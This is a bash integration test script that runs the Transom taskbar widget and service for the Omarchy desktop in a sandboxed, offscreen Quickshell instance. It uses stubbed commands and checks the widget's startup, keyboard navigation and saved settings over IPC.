#!/bin/bash
# The top-bar widget (BarWidget.qml) loaded for real next to the real
# Service.qml, and driven through its own functions. Node tests cover the
# .js logic only; this catches what only shows when QML runs: a widget that
# never counted itself with the service (found live 2026-11-23), the
# dropdown's rows and keyboard, and what each control saves.
#
# Nothing can reach the desktop or the user's files:
# - Qt's offscreen platform, so no window appears; Omarchy's KeyboardPanel (a
#   full-screen layer-shell surface) is swapped for a stub that builds the
#   dropdown's content in place; every other Ui component is Omarchy's own.
# - HOME and the XDG folders point into a throwaway folder, so transom.json
#   and shell.json are scratch files (Transom finds both through HOME).
# - No Hyprland connection (HYPRLAND_INSTANCE_SIGNATURE unset), and no
#   display: WAYLAND_DISPLAY, DISPLAY and QT_QPA_PLATFORMTHEME unset (a gtk3
#   platform theme starts GTK even offscreen, and it would connect to the
#   real compositor through a display left set).
# - A private D-Bus that can start nothing (nested-bus.conf, sealed.sh), so
#   the service's SystemTray never joins the desktop's session bus as a
#   second tray host, and no portal or accessibility bus answers it. The
#   end of the test reads these seals back from the running process: its
#   bus, HOME and XDG folders, and that the four variables above are gone.
#   (XDG_RUNTIME_DIR stays the real one: qs ipc finds the test's instance
#   through a socket there, not over D-Bus.)
# - It also loads the real ui/AppIcon.qml and ui/MenuItemRow.qml with icons
#   of its own (a theme icon in Qt's unthemed fallback folder, files, a tray
#   app's icon folder), to check which load on the main thread.
# - It runs a copy of the repo with BarWindow.qml (the bars, layer-shell
#   windows the offscreen platform can't make) swapped for a stub; the
#   service and the widget are the real files.
# - Logging stand-ins for every command Transom can run come first on PATH;
#   the test fails if any was called.
set -uo pipefail
repo=$(cd "$(dirname "$0")/.." && pwd)
dir=$(mktemp -d -t transom-widget.XXXXXX)
qs_pid=""
qs2_pid=""
real_bus=${DBUS_SESSION_BUS_ADDRESS:-}
source "$repo/tests/sealed.sh"
trap '[ -n "$qs_pid" ] && kill $qs_pid 2>/dev/null; [ -n "$qs2_pid" ] && kill $qs2_pid 2>/dev/null; sealed_bus_stop; rm -rf "$dir"' EXIT
sealed_bus_start "$repo/tests/nested-bus.conf" || exit 1
bus=$SEALED_BUS

# The repo (code only), with the bars stubbed.
mkdir -p "$dir/repo"
(cd "$repo" && tar --exclude=.git --exclude=media --exclude=branding --exclude=preview.png -cf - .) | (cd "$dir/repo" && tar -xf -)
printf 'import QtQuick\n// Test stand-in for the bars.\nQtObject { property var screen: null; property var bar: null }\n' > "$dir/repo/src/BarWindow.qml"
mv "$dir/repo/src/read-capped" "$dir/repo/src/read-capped.real"
# While $dir/slow exists, a read stalls past its deadline (under load);
# with $dir/slowat (a number), only that read from then does
# ($dir/slowcount counts them); while $dir/delay exists, each read takes 1 s.
cat > "$dir/repo/src/read-capped" <<WRAP
#!/bin/bash
[ -e "$dir/slow" ] && sleep 4
if [ -e "$dir/slowat" ]; then n=\$(( \$(cat "$dir/slowcount" 2>/dev/null || echo 0) + 1 )); echo \$n > "$dir/slowcount"; [ "\$n" = "\$(cat "$dir/slowat")" ] && sleep 4; fi
[ -e "$dir/delay" ] && sleep 1
exec "$dir/repo/src/read-capped.real" "\$@"
WRAP
chmod +x "$dir/repo/src/read-capped"
# write-swap, wrapped: while $dir/full exists, the text is cut short (a full
# disk); while $dir/race holds JSON, that's saved over the file just
# before the swap (another program's save landing between the save's read
# and its write), once, or every time while $dir/raceall exists; while
# $dir/noexchange exists, the disk can't swap files; while $dir/hangwrite
# exists, it stalls past its deadline.
mv "$dir/repo/src/write-swap" "$dir/repo/src/write-swap.real"
mkdir -p "$dir/noxbin"
printf '#!/bin/sh\nfor a; do [ "\$a" = --exchange ] && exit 1; done\nexec /usr/bin/mv "\$@"\n' > "$dir/noxbin/mv"; chmod +x "$dir/noxbin/mv"
cat > "$dir/repo/src/write-swap" <<WRAP
#!/bin/bash
echo "run \$2" >> "$dir/writes"
if [ -e "$dir/repoint" ]; then ln -sfn "\$(cat "$dir/repoint")" "\$1"; rm "$dir/repoint"; fi
if [ -e "$dir/race" ]; then sed "s/__N__/\$(date +%N)/" "$dir/race" > "\$1"; [ -e "$dir/raceall" ] || rm "$dir/race"; fi
[ -e "$dir/noexchange" ] && export PATH="$dir/noxbin:\$PATH"
[ -e "$dir/keep" ] && export PATH="$dir/keepbin:\$PATH"
[ -e "$dir/hangwrite" ] && sleep 7
if [ -e "$dir/full" ]; then head -c 10 | "$dir/repo/src/write-swap.real" "\$@"; exit; fi
exec "$dir/repo/src/write-swap.real" "\$@"
WRAP
chmod +x "$dir/repo/src/write-swap"

home="$dir/home"
mkdir -p "$dir/cfg/Ui" "$home/.config/omarchy" "$home/.local/state" "$home/.xdg-state" "$home/.cache" "$home/.local/share" "$dir/bin"
# Omarchy's colors follow the theme in use; read it where it is.
[ -e "${XDG_CONFIG_HOME:-$HOME/.config}/omarchy/current" ] && ln -s "$(readlink -f "${XDG_CONFIG_HOME:-$HOME/.config}/omarchy/current")" "$home/.config/omarchy/current"
ln -s /usr/share/omarchy/shell/Commons "$dir/cfg/Commons"
for f in /usr/share/omarchy/shell/Ui/*; do
  [ "$(basename "$f")" = KeyboardPanel.qml ] || ln -s "$f" "$dir/cfg/Ui/"
done
cat > "$dir/cfg/Ui/KeyboardPanel.qml" <<'EOF'
import QtQuick
// Test stand-in for Omarchy's KeyboardPanel: the properties Transom's
// widget uses, its content built at once, and never a window.
Item {
  id: root
  required property Item anchorItem
  property var owner: null
  property QtObject bar: null
  property bool open: false
  property Item focusTarget: null
  property int contentWidth: 640
  property int contentHeight: 700
  property Component content: null
  readonly property Item loadedContent: loader.item
  readonly property real loadedContentHeight: loader.item ? loader.item.implicitHeight : 0
  function fittedContentWidth(w) { return w }
  function fittedContentHeight(h, max) { return Math.min(h, max) }
  width: contentWidth
  height: 2000
  Loader { id: loader; sourceComponent: root.content; width: root.contentWidth; height: 2000 }
}
EOF

# Every command Transom runs, logged instead of run.
for c in omarchy omarchy-shell omarchy-launch-tui omarchy-launch-editor uwsm-app gtk-launch xdg-terminal-exec notify-send; do
  printf '#!/bin/sh\necho "%s $*" >> "%s/calls.txt"\n' "$c" "$dir" > "$dir/bin/$c"
  chmod +x "$dir/bin/$c"
done
# omarchy-shell only logs, unless $dir/omarchy says how Omarchy answers a
# change to its top bar: "acts" (does it, then answers, as Omarchy does),
# "lands" (does it, but the command fails: past its deadline), "refuses"
# (answers "ok" and does nothing, as with a clone on the bar), "fails",
# "markfails" (puts and takes out as "acts", but the mark fails: does
# nothing, exit 1).
cat > "$dir/bin/omarchy-shell" <<STANDIN
#!/bin/sh
echo "omarchy-shell \$*" >> "$dir/calls.txt"
how=\$(cat "$dir/omarchy" 2>/dev/null)
case "\$how:\$2" in
  acts:putBarWidget|acts:setPluginEnabled|lands:putBarWidget|lands:setPluginEnabled|markfails:putBarWidget|markfails:setPluginEnabled)
    qs ipc -p "$dir/cfg" --any-display call transom.widgettest omarchyDoes "\$2" "\$3" "" "" >/dev/null 2>&1 ;;
  acts:setBarWidget|lands:setBarWidget)
    qs ipc -p "$dir/cfg" --any-display call transom.widgettest omarchyDoes "\$2" "\$3" "\$4" "\$5" >/dev/null 2>&1 ;;
esac
case "\$how" in lands|fails) exit 1 ;; esac
[ "\$how:\$2" = markfails:setBarWidget ] && exit 1
exit 0
STANDIN
chmod +x "$dir/bin/omarchy-shell"
# hyprctl answers a dispatch "ok" on its output, and `-j clients` with
# $dir/clients (then fails, with $dir/clientsfail; slowed by the seconds
# in $dir/clientsdelay), as the real one does.
# While $dir/hyprslow
# holds a number, each answer takes that many seconds (a busy Hyprland).
printf '#!/bin/sh\necho "hyprctl $*" >> "%s/calls.txt"\ncase "$1" in repl|dispatch) [ -e "%s/hyprslow" ] && sleep "$(cat "%s/hyprslow")"; echo ok ;; esac\nif [ "$1 $2" = "-j clients" ]; then [ -e "%s/clientsdelay" ] && sleep "$(cat "%s/clientsdelay")"; cat "%s/clients" 2>/dev/null; [ -e "%s/clientsfail" ] && exit 1; fi\nexit 0\n' "$dir" "$dir" "$dir" "$dir" "$dir" "$dir" "$dir" > "$dir/bin/hyprctl"
chmod +x "$dir/bin/hyprctl"
# omarchy-bar-text-color: logs its arguments to btc.log and answers what
# $dir/btc holds (a color by default), as the clear bar's checks set it;
# while $dir/btcdelay holds a number, it takes that many seconds.
printf '#!/bin/sh\necho "$*" >> "%s/btc.log"\necho "$MAGICK_WIDTH_LIMIT $MAGICK_HEIGHT_LIMIT $MAGICK_AREA_LIMIT" > "%s/btcenv"\nif [ -e "%s/btcswap" ]; then f=$(cat "%s/btcswap"); rm -f "%s/btcswap"; cp "$f" "$f.new"; mv "$f.new" "$f"; fi\nfor a; do [ "$prev" = --background ] && stat -L -c %%i "$a" > "%s/btcino"; prev=$a; done\n[ -e "%s/btcdelay" ] && sleep "$(cat "%s/btcdelay")"\ncat "%s/btc" 2>/dev/null || echo "#123456"\n' "$dir" "$dir" "$dir" "$dir" "$dir" "$dir" "$dir" "$dir" "$dir" > "$dir/bin/omarchy-bar-text-color"
chmod +x "$dir/bin/omarchy-bar-text-color"
# trun <name> <seconds> [code]: a run for the Runner checks, logged to
# runner.txt as it starts and ends.
printf '#!/bin/sh\necho "start $1" >> "%s/runner.txt"\nsleep "$2"\necho "end $1" >> "%s/runner.txt"\nexit "${3:-0}"\n' "$dir" "$dir" > "$dir/bin/trun"
chmod +x "$dir/bin/trun"
# timeout: its deadline and the command it guards are logged (not the
# command's arguments, which that command's own stand-in logs), then the
# real timeout runs it, so deadlines still apply.
# A read-capped run is logged whole (its file), anything else to the
# command.
# While $dir/hang exists, a read-capped run hangs without even its deadline
# (as if the helper never got going): only CappedRead's backstop ends it.
# A Runner's run of trun-hang does the same: only Runner's backstop ends it.
printf '#!/bin/sh\ncase "$4" in *read-capped) echo "timeout $*" ;; *) echo "timeout $1 $2 $3 $4" ;; esac >> "%s/calls.txt"\ncase "$4" in *read-capped) [ -e "%s/hang" ] && exec sleep 30 ;; trun-hang) exec sleep 20 ;; esac\nexec /usr/bin/timeout "$@"\n' "$dir" "$dir" > "$dir/bin/timeout"
chmod +x "$dir/bin/timeout"

# Omarchy's state folder as it is: current/theme is the theme's folder, and
# current/background a link a wallpaper switch re-points (ln -nsf).
mkdir -p "$home/.local/state/omarchy/current/theme/backgrounds"
# Pictures by their first bytes (only those are asked about); a video, and
# a picture too big to ask about (sparse: 70 MB that takes no room).
b="$home/.local/state/omarchy/current/theme/backgrounds"
printf '\211PNG\r\n\032\nx' > "$b/1.png"; printf '\377\330\377\340y' > "$b/2.png"
printf '\000\000\000\030ftypmp42' > "$b/3.png"; printf '\211PNG\r\n\032\nz' > "$b/4.png"; truncate -s 70M "$b/4.png"
ln -s "$home/.local/state/omarchy/current/theme/backgrounds/1.png" "$home/.local/state/omarchy/current/background"

# Omarchy's bar layout with the widget on it, and Transom not in plugins
# (an `omarchy plugin add --enable` install).
cat > "$home/.config/omarchy/shell.json" <<'EOF'
{
  "bar": { "layout": { "right": [{ "id": "omarchy.clock" }, { "id": "io.github.cwilliams5.transom" }] } },
  "plugins": []
}
EOF

# Icons for the icon checks. Offscreen, with no platform theme, Qt has no
# icon theme folders at all, so the theme icons (transom-test, transom-test2)
# go in its unthemed fallback folder, <XDG_DATA_DIRS>/pixmaps; icon files;
# and a tray app's own icon folder (image://icon/<name>?path=<folder>).
mkdir -p "$dir/xdgdata/pixmaps" "$dir/icons/tray"
python3 -c '
import sys, zlib, struct
def chunk(t, d): return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xffffffff)
row = b"\x00" + bytes([200, 60, 60, 255]) * 48
sys.stdout.buffer.write(b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 48, 48, 8, 6, 0, 0, 0)) + chunk(b"IDAT", zlib.compress(row * 48)) + chunk(b"IEND", b""))
' > "$dir/icons/red.png"
for f in xdgdata/pixmaps/transom-test.png xdgdata/pixmaps/transom-test2.png icons/file1.png icons/file2.png icons/file3.png icons/tray/transom-tray-only.png; do
  cp "$dir/icons/red.png" "$dir/$f"
done

cat > "$dir/cfg/shell.qml" <<EOF
import QtQuick
import Quickshell
import qs.Commons
import "file://$dir/repo/src" as T
import "file://$dir/repo/src/widgets" as TW
import "file://$dir/repo/src/ui" as TU
import "file://$dir/repo/src/Settings.js" as TS
import "file://$dir/repo/src/TrayModel.js" as TTM
import "file://$dir/repo/src/Look.js" as TLK
import qs.Commons as TC
ShellRoot {
  // The bar config the plugin host hands a service: Omarchy's bar section.
  QtObject {
    id: fakeShell
    property var barConfig: ({ layout: Object.assign({}, widgetOnLayout ? { right: [{ id: "io.github.cwilliams5.transom" }] } : {}, moreLayout), background: background })
    // Other sections of Omarchy's bar (its tray's drawer is "tray").
    property var moreLayout: ({})
    property bool widgetOnLayout: true
    // Omarchy's bar background: "" (opaque), "glassy" or "none" (clear).
    property string background: ""
    property bool sessionLocked: false
    property var bar: ({ barHidden: false })
    property string pluginId: "io.github.cwilliams5.transom"
  }
  T.Service { id: svc; shell: fakeShell; startupGraceMs: 1500; saveDelayMs: 0 }
  // What Omarchy's bar hands a widget. shell is null, so the widget finds
  // the service through Registry.js, as on a bar that isn't Omarchy's.
  QtObject {
    id: fakeBar
    property color foreground: "white"
    property color barForeground: "white"
    property color background: "black"
    property color urgent: "red"
    property bool foregroundAnimationEnabled: false
    property string fontFamily: "sans"
    property bool vertical: false
    property string position: "top"
    property int barSize: 26
    property var shell: null
    function hideTooltip(item) {}
    function showTooltip(item, text) {}
  }
  // Show desktop (widgets/ShowDesktop.qml) on a stand-in bar, with fake
  // windows: its minimize chain is a sleep, and restores are only recorded.
  QtObject {
    id: fakeTaskbar
    property int barSize: 26
    property color foreground: "white"
    property color barForeground: "white"
    property string fontFamily: "sans"
    property string chainCommand: "sleep 1"
    property var minimizes: []
    property var restores: []
    // A restore's done(ok) comes later, as the real one's does (after its
    // run), when the test answers it (sdAnswer); never for an empty
    // restore, as the real one gives none.
    property var pendingDone: []
    function minimizeCommand(addresses) { minimizes = minimizes.concat([addresses.join(",")]); return chainCommand }
    function restoreWindows(addresses, workspaceId, done) {
      restores = restores.concat([workspaceId + ":" + addresses.join(",")])
      if (done && addresses.length > 0) pendingDone = pendingDone.concat([done])
    }
    function dismissPopups() {}
  }
  TW.ShowDesktop { id: sd; bar: fakeTaskbar; workspaceId: 2; toplevels: [] }
  // A menu card with 30 rows of 30 px, to see it scroll past its room.
  Item {
    TU.MenuCard {
      id: card
      Repeater { model: 30; delegate: Rectangle { width: 100; height: 30 } }
    }
  }
  // What Transom hands a hosted Omarchy widget as its bar: its summons.
  TU.OmarchyBarApi { id: barApi; service: svc }
  // Omarchy 4.6's side of hosting: it builds a widget only while its own
  // bar's layout has it ("+" ids always, as 4.5 builds every one).
  Component { id: builtWidget; Item { implicitWidth: 40; implicitHeight: 20 } }
  property var catalogueIds: []
  function placed(id) {
    var layout = fakeShell.barConfig.layout
    return Object.keys(layout).some(function(section) { return layout[section].some(function(entry) { return entry.id === id }) })
  }
  function syncCatalogue() {
    var widgets = {}
    catalogueIds.forEach(function(given) {
      var id = given.replace("+", "")
      widgets[id] = { component: id !== given || placed(id) ? builtWidget : null, metadata: { firstParty: true } }
    })
    svc.barWidgetRegistry = { widgets: widgets }
  }
  // A widget on the taskbar, and the taskbar's real right-click menu (never
  // shown: its rows are read and clicked).
  Item { TW.OmarchyWidget { id: hosted; bar: svc } }
  T.BarMenu { id: barMenu; bar: svc }
  function menuRows() {
    var out = []
    var look = function(item) {
      if (!item || !item.visible) return
      if (item.triggered !== undefined && item.separator === false) out.push(item)
      for (var i = 0; i < item.children.length; i++) look(item.children[i])
    }
    look(barMenu.content[0])
    return out
  }
  // The drop's hold (ui/DragSettle.qml) on its own.
  TU.DragSettle { id: settle; holdMs: 700; easeMs: 700 }
  // Runner.qml on its own, with short limits, running trun; what each run's
  // done(ok) said, in order. And done(ok) of the service's real restores.
  T.Runner { id: tr; name: "test"; cap: 3; staleMs: 2500 }
  QtObject { id: doneLog; property var runner: []; property var service: [] }
  // An app icon and a menu row, for the icon checks.
  Item {
    width: 300
    TU.AppIcon { id: appIcon; width: 24; height: 24 }
    TU.MenuItemRow { id: menuRow; text: "row" }
  }
  // Each Image in it: status 1 ready, 2 loading, 3 failed.
  function images(item) {
    var out = []
    for (var i = 0; i < item.children.length; i++) {
      var c = item.children[i]
      if (c.asynchronous !== undefined && c.sourceSize !== undefined) out.push({ status: c.status, async: c.asynchronous, source: String(c.source) })
    }
    return out
  }
  // Not loaded at first: the start-up grace is tested before it appears.
  Loader { id: widgetLoader; active: false; sourceComponent: Component { T.BarWidget { bar: fakeBar } } }
  readonly property var w: widgetLoader.item
  ShellIpc {
    target: "transom.widgettest"
    function state(): string {
      return JSON.stringify({
        loaded: !!w, ready: !!w && w.serviceReady, copies: svc.widgetCopies, problem: svc.settingsProblem,
        onBar: svc.widgetOnBar, shown: svc.taskbarShown, iconShown: svc.topBarIconShown,
        warn: svc.iconKeepsTransomOn, width: w ? w.implicitWidth : -1,
        keys: w ? w.navKeys : [], cursor: w ? w.cursorKey : "", hidden: svc.hidden,
        autohide: svc.settings.autohide === true, locked: svc.locked, agent: svc.agentId, bars: svc.barCount,
        fg: String(svc.foreground), barFg: String(svc.barForeground), inverse: String(svc.barForegroundInverse),
        themeText: String(svc.themeText), mist: svc.mist,
        apiFg: String(barApi.foreground), apiBarFg: String(barApi.barForeground), apiBg: String(barApi.background),
        themeBg: String(TC.Color.bar.background),
        apiHidden: barApi.barHidden, apiLocked: barApi.sessionLocked,
        // What omarchy-bar-text-color must be asked, worked out here from Omarchy's own values.
        contrastHex: TLK.hex(TC.Color.background),
        helperArgs: "bottom " + TC.Style.bar.sizeHorizontal + " " + TLK.hex(TC.Color.bar.text) + " " + TLK.hex(TC.Color.background)
      })
    }
    function move(dx: int, dy: int): string { w.moveCursor(dx, dy); return w.cursorKey }
    function cursor(key: string): string { w.cursorKey = key; return key }
    function activate(): string { w.activateCursor(); return w.cursorKey }
    function maxIcons(n: int): string { w.setMaxIcons(n); return "ok" }
    function hideBar(): string { return svc.hideTaskbar() }
    function showBar(): string { return svc.showTaskbar() }
    function widget(on: bool): string { widgetLoader.active = on; return String(svc.widgetCopies) }
    // As Omarchy's Dropdown does on a pick: assign its value, then emit changed.
    function pick(key: string, value: string): string {
      var d = w.dropdowns[key]
      if (!d) return "no dropdown"
      d.value = value
      d.changed(value)
      return "ok"
    }
    function dropdownValue(key: string): string { var d = w.dropdowns[key]; return d ? String(d.value) : "no dropdown" }
    function queueMaxIcons(n: int): string { w.queueMaxIcons(n); return "ok" }
    function visibleIcon(): string { return String(w.visible) }
    function focus(address: string): string { svc.focusWindow(address); return "ok" }
    function restore(address: string, workspace: int): string { svc.restoreWindow(address, workspace); return "ok" }
    function minimizeCmd(address: string): string { return svc.minimizeCommand([address]) }
    function look(background: string): string { fakeShell.background = background; return svc.look }
    function lock(on: bool): string { fakeShell.sessionLocked = on; return "ok" }
    function clearAnswer(answer: string, question: string): string { svc.takeClearAnswer(answer, question); return "ok" }
    function tint(style: string, onCard: bool): string { return String(svc.iconTintFor(style, onCard)) }
    // An app icon's shading direction on a backdrop: dark backdrop, light shades.
    function iconDark(backdrop: string): string { appIcon.backdrop = backdrop; return String(appIcon.darkBar) }
    // Omarchy's widget catalogue, as the host hands it over (ids, comma
    // separated; "+" before one that's built wherever it is).
    function catalogue(ids: string): string { catalogueIds = ids.split(","); syncCatalogue(); return "ok" }
    function url(id: string): string { return String(svc.widgetUrl(id)) }
    function moreLayout(json64: string): string { fakeShell.moreLayout = JSON.parse(Qt.atob(json64)); syncCatalogue(); return "ok" }
    // The drawer's ids, "*" after one that carries Transom's mark.
    function drawer(): string {
      return (fakeShell.moreLayout.tray || []).map(function(entry) { return entry.id + (entry.placedBy === "io.github.cwilliams5.transom" ? "*" : "") }).join(" ")
    }
    // What Omarchy does (PluginRegistry.qml): putBarWidget adds an entry
    // only where there's none; setPluginEnabled false takes out the first
    // entry in its section order; setBarWidget sets a key on the tray's.
    function omarchyDoes(what: string, id: string, key: string, value: string): string {
      var layout = JSON.parse(JSON.stringify(fakeShell.moreLayout))
      if (what === "putBarWidget" && !placed(id)) layout.tray = [{ id: id }].concat(layout.tray || [])
      if (what === "setPluginEnabled") {
        var done = false
        ;["left", "centerBegin", "center", "centerEnd", "right", "tray"].forEach(function(section) {
          var entries = layout[section] || []
          for (var i = 0; i < entries.length && !done; i++) if (entries[i].id === id) { entries.splice(i, 1); done = true }
        })
      }
      if (what === "setBarWidget") (layout.tray || []).forEach(function(entry) { if (entry.id === id) entry[key] = JSON.parse(value) })
      fakeShell.moreLayout = layout
      syncCatalogue()
      return "ok"
    }
    function host(id: string): string { hosted.settings = { id: id }; return String(!!hosted.widget) }
    function menuPage(page: string): string { barMenu.page = page; return "ok" }
    // The menu's rows, "✓ " before a ticked one.
    function menu(): string { return menuRows().map(function(row) { return (row.checked ? "✓ " : "") + row.text }).join("\\n") }
    function menuClick(name: string, times: int): string {
      var row = menuRows().filter(function(row) { return row.text.split("  ·")[0] === name })[0]
      if (!row) return "no row"
      for (var i = 0; i < times; i++) row.triggered()
      return "ok"
    }
    function menuNote(): bool { return barMenu.drawerNoteShown }
    function trRun(name: string, secs: string, key: string, keep: bool, deadline: int, code: int): string {
      tr.run([name === "hang" ? "trun-hang" : "trun", name, secs, String(code)], { key: key, keep: keep, deadline: deadline,
        done: function(ok) {
          doneLog.runner = doneLog.runner.concat([name + ":" + ok])
          if (name === "boom") throw new Error("a caller that fails")
        } })
      return "ok"
    }
    function trState(): string { return JSON.stringify({ done: doneLog.runner, waiting: tr.queue.length, running: !!tr.current }) }
    function trReset(): string { doneLog.runner = []; return "ok" }
    function restoreMany(addresses: string, workspace: int): string {
      svc.restoreWindows(addresses.split(" "), workspace, function(ok) { doneLog.service = doneLog.service.concat([ok]) })
      return "ok"
    }
    function serviceDone(): string { return JSON.stringify(doneLog.service) }
    // List changes as the bar's menus make them: quick launch's pin (the
    // service's own), and a tray icon hidden as Tray.qml does it.
    function pinQL(id: string): string { svc.pinToQuickLaunch(id); return "ok" }
    function hideTray(name: string): string {
      svc.updateWidget("tray", { hidden: TS.listEdit(TTM.SETTINGS, "hidden", function(hidden) { return hidden.indexOf(name) < 0 ? hidden.concat([name]) : hidden }) })
      return "ok"
    }
    function launch(id: string): string { svc.launchEntry({ id: id, runInTerminal: false }); return "ok" }
    function openFile(): string { svc.openSettingsFile(); return "ok" }
    function saveDelay(ms: int): string { svc.saveDelayMs = ms; return "ok" }
    // The watcher's read of a file still missing from the same folder.
    function missingRead(): string { svc.takeUserRead("missing", "", svc.viewFile); return "ok" }
    // The service as it is before its first read (on), and after (off).
    function unread(on: bool): string { svc.settingsRead = !on; return "ok" }
    function windowOpened(address: string): string { svc.windowOpened(address); return "ok" }
    // The IPC show and hide answers (qs ipc takes "show" for its own command).
    function showHide(show: bool): string { return show ? svc.showTaskbar() : svc.hideTaskbar() }
    // A hosted widget saving its settings (Omarchy's widgets call this).
    function hostedSaveAs(module: string, id: string, json64: string): string {
      var was = barApi.moduleName
      barApi.moduleName = module
      var ok = barApi.shell.updateEntryInline(id, JSON.parse(Qt.atob(json64)))
      barApi.moduleName = was
      return String(ok)
    }
    function hostedSave(id: string, json64: string): string {
      var was = barApi.moduleName
      barApi.moduleName = id
      var ok = barApi.shell.updateEntryInline(id, JSON.parse(Qt.atob(json64)))
      barApi.moduleName = was
      return String(ok)
    }
    function settleStart(json64: string, key: string): string {
      var seen = Object.create(null), given = JSON.parse(Qt.atob(json64))
      for (var k in given) seen[k] = given[k]
      settle.start(seen, key)
      return "ok"
    }
    function settleState(key: string, at: real): string { return JSON.stringify({ holding: settle.holding, easing: settle.easing, dropped: settle.dropped, offset: settle.offset(key, at) }) }
    // The ghost-window check with these addresses as Quickshell's, and what it found.
    function windowCheck(addresses: string): string { svc.checkWindows(addresses.split(" ")); return "ok" }
    function ghosts(): string { return Object.keys(svc.ghostWindows).sort().join(" ") }
    function setIcon(on: bool): string { svc.setTopBarIconShown(on); return "ok" }
    function layout(on: bool): string { fakeShell.widgetOnLayout = on; return String(svc.widgetOnBar) }
    // Several changes in one tick, as a script or a fast hand could make.
    function fiveSaves(): string {
      svc.updateWidget("bar", { locked: true })
      svc.updateWidget("bar", { autohide: true })
      svc.updateWidget("bar", { pointerToWindow: true })
      svc.updateWidget("bar", { hideWithTopBar: false })
      svc.updateWidget("bar", { iconTint: "text" })
      return "ok"
    }
    function sdAnswer(ok: bool): string {
      var waiting = fakeTaskbar.pendingDone
      fakeTaskbar.pendingDone = []
      waiting.forEach(function(done) { done(ok) })
      return String(waiting.length)
    }
    function sdReset(chain: string, deadline: int, settle: int): string {
      fakeTaskbar.minimizes = []; fakeTaskbar.restores = []; fakeTaskbar.chainCommand = chain; fakeTaskbar.pendingDone = []
      sd.chainDeadlineMs = deadline; sd.settleMs = settle; sd.workspaceId = 2; sd.minimizedByUs = ({}); sd.pruneFor = ({}); sd.pruneMs = 300
      return "ok"
    }
    // Base64: qs ipc splits an argument at its commas.
    // The slider's wheel, as the overlay on it calls it (no scrolling panel).
    function wheel(deltaY: int): string { return String(w.sliderWheel(deltaY, null)) }
    function menuTop(): string {
      card.maxHeight = 300
      card.contentY = 200
      var scrolled = card.contentY
      card.toTop()
      return scrolled + "," + card.contentY
    }
    function menuCard(room: int): string {
      card.maxHeight = room
      return JSON.stringify({ height: Math.round(card.height), full: Math.round(card.fullHeight), scrolls: card.scrolls })
    }
    function sdWindows(json64: string): string { sd.toplevels = JSON.parse(Qt.atob(json64)); return "ok" }
    function sdWorkspace(id: int): string { sd.workspaceId = id; return "ok" }
    function sdClick(): string { sd.clicked(); return "ok" }
    function sdState(): string {
      return JSON.stringify({ busy: sd.busy, queued: sd.queued, minimizes: fakeTaskbar.minimizes, restores: fakeTaskbar.restores, windows: sd.toplevels.length, open: sd.openWindows(),
        record: sd.minimizedByUs[sd.workspaceId] || [] })
    }
    function topBar(hidden: bool): string { fakeShell.bar = { barHidden: hidden }; return String(svc.hidden) }
    // Icons, read in the same call that sets them: a synchronous load is
    // over (ready or failed) by then, an asynchronous one still loading.
    function icon(json64: string, style: string): string {
      appIcon.iconStyle = style
      appIcon.sources = JSON.parse(Qt.atob(json64))
      return iconState()
    }
    function iconState(): string { return JSON.stringify({ images: images(appIcon), current: String(appIcon.current), candidates: appIcon.candidates.length }) }
    function iconSwap(first64: string, then64: string): string {
      appIcon.sources = JSON.parse(Qt.atob(first64))
      appIcon.sources = JSON.parse(Qt.atob(then64))
      return iconState()
    }
    function summon(id: string, json64: string): string { barApi.shell.summon(id, Qt.atob(json64)); return "ok" }
    function rowIcon(url: string): string { menuRow.iconSource = url; return JSON.stringify(images(menuRow)) }
  }
}
EOF

# The release defaults, with the taskbar saved as hidden.
node -e 'console.log(JSON.stringify(require(process.argv[1]).layout()))' "$dir/repo/src/Defaults.js" | jq '.bar.visible = false' > "$home/.config/omarchy/transom.json"
chmod 644 "$home/.config/omarchy/transom.json"

export PATH="$dir/bin:$PATH"
env -u WAYLAND_DISPLAY -u DISPLAY -u HYPRLAND_INSTANCE_SIGNATURE -u QT_QPA_PLATFORMTHEME \
  DBUS_SESSION_BUS_ADDRESS="$bus" \
  HOME="$home" XDG_CONFIG_HOME="$home/.config" XDG_STATE_HOME="$home/.xdg-state" \
  XDG_CACHE_HOME="$home/.cache" XDG_DATA_HOME="$home/.local/share" \
  XDG_DATA_DIRS="$dir/xdgdata:${XDG_DATA_DIRS:-/usr/local/share:/usr/share}" \
  QT_QPA_PLATFORM=offscreen qs -p "$dir/cfg" > "$dir/log.txt" 2>&1 &
qs_pid=$!

fail=0
# --any-display: the test's Quickshell has no display, and qs ipc otherwise
# looks only on this one; -p still finds only the test's own instance.
ipc() { qs ipc -p "$dir/cfg" --any-display call "$@"; }
wt() { ipc transom.widgettest "$@" 2>/dev/null; }
st() { wt state | jq -r "$1"; }
# Waits (up to 8 s) for a state expression to give a value.
waitst() { local n; for n in $(seq 40); do [ "$(st "$1")" = "$2" ] && return; sleep 0.2; done; }
file() { jq -c "$1" "$home/.config/omarchy/transom.json" 2>/dev/null; }
check() { if [ "$2" = "$3" ]; then echo "ok - $1"; else echo "not ok - $1"; echo "    got:  $2"; echo "    want: $3"; fail=1; fi; }
for _ in $(seq 1 60); do [ "$(st .loaded 2>/dev/null)" = "false" ] && break; sleep 0.25; done

check "start-up, the widget listed but not loaded yet: a saved hidden is kept (no flash)" "$(st .onBar),$(st .shown)" "true,false"
check "...and the file, written readable by others (as Transom 0.2 did), made private at the first read" "$(stat -c %a "$home/.config/omarchy/transom.json")" "600"
sleep 1.8
check "...the grace over and still no widget: the taskbar shows (no way back otherwise, R1-M1)" "$(st .onBar),$(st .shown)" "false,true"
check "...without clearing the saved hidden" "$(file .bar.visible)" "false"
wt widget true >/dev/null
for _ in $(seq 1 60); do [ "$(st .ready 2>/dev/null)" = "true" ] && break; sleep 0.25; done
sleep 0.3
check "the widget arrives: hidden again, as saved" "$(st .copies),$(st .shown)" "1,false"
wt showBar >/dev/null; sleep 0.4
check "Show: shown and saved" "$(st .shown),$(file .bar.visible)" "true,null"

check "the widget loads and finds the service (through Registry.js)" "$(st .ready)" "true"
check "...and counts itself with it (the widget never did, 2026-11-23)" "$(st .copies)" "1"
check "the rows the keyboard stops on" "$(st '.keys | join(" ")')" "shown autohide withTopBar locked pointer topBarIcon tray overflow maxIcons trayClick quicklaunch tasks iconsOnly activeClick combine thumbnails plainTitles windows appIcons windowIcons menu file"
check "the first key lands on the first row" "$(wt move 0 1)" "shown"
check "down moves to the next" "$(wt move 0 1)" "autohide"

wt activate >/dev/null; sleep 0.4
